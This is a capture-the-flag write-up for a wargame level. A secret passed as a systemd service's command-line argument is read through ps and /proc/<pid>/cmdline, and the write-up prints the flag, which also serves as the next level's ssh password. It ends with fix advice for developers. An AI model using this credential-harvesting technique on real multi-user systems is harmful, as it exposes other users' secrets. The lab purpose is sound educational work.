# level01 — secret leaked in process command-line arguments

## Flag
kooda7puivaav1idi4f57q8iq0

## TL;DR
A systemd service (`gargoyle`) runs as flag01 and is started with the flag as a
**command-line argument**. Command-line arguments are world-readable through
`ps` and `/proc/<pid>/cmdline`, so any user can read the running process's args —
no exploit code needed.

## Recon — find the flag01 process
```sh
id
find / -user flag01 2>/dev/null | grep -v /proc     # -> the gargoyle unit/binary
ps aux | grep -i gargoyle                            # it's running, as flag01
systemctl cat gargoyle                               # read its unit definition
```
`systemctl cat gargoyle` reveals the smoking gun:
```
ExecStart=/opt/snowcrash/level01/gargoyle kooda7puivaav1idi4f57q8iq0
```
The flag is passed **as an argument** to the long-running process.

## The vulnerability
On Linux, a process's argument vector is exposed to everyone:
- `ps aux` prints the full command line of every process.
- `/proc/<pid>/cmdline` is world-readable and holds the raw NUL-separated args.

A secret placed there is effectively public to any local user, no matter what
user the process runs as.

## Exploit
Read the argument straight from `/proc`, resolving the pid dynamically:
```sh
cat /proc/$(pgrep -o -f /opt/snowcrash/level01/gargoyle)/cmdline | tr '\0' ' '; echo
# -> /opt/snowcrash/level01/gargoyle kooda7puivaav1idi4f57q8iq0
```
(`ps aux | grep gargoyle` shows the same thing.)
```sh
ssh level02@localhost -p 4242
# Password: kooda7puivaav1idi4f57q8iq0
```

## Why it works
The kernel keeps each process's `argv` readable via `/proc/<pid>/cmdline`, and the
unit file bakes the secret into `ExecStart`. `pgrep -o` picks the oldest matching
pid; `tr '\0' ' '` turns the NUL separators into spaces so we can read it. The
service's privileges (running as flag01) are irrelevant — the leak is in the
argument list, which is not protected.

## Likely defense questions
- **Why `/proc/<pid>/cmdline` and not just `ps`?** Both work; `/proc` is the raw
  source `ps` itself reads. Showing `/proc` proves you understand where the data
  lives.
- **Does the service's user matter?** No. Argument vectors are world-readable
  regardless of the owning user, which is exactly why args are a bad place for
  secrets.
- **What if the process restarts / pid changes?** `pgrep -o -f` resolves the pid
  at runtime, so the command keeps working.

## Security lesson & fix
Never pass secrets as command-line arguments — any local user can read them via
`ps` or `/proc/<pid>/cmdline`. Pass secrets through an **environment file with
restrictive permissions** (`EnvironmentFile=` mode 600), via **stdin**, or from a
secrets manager — never on the command line.
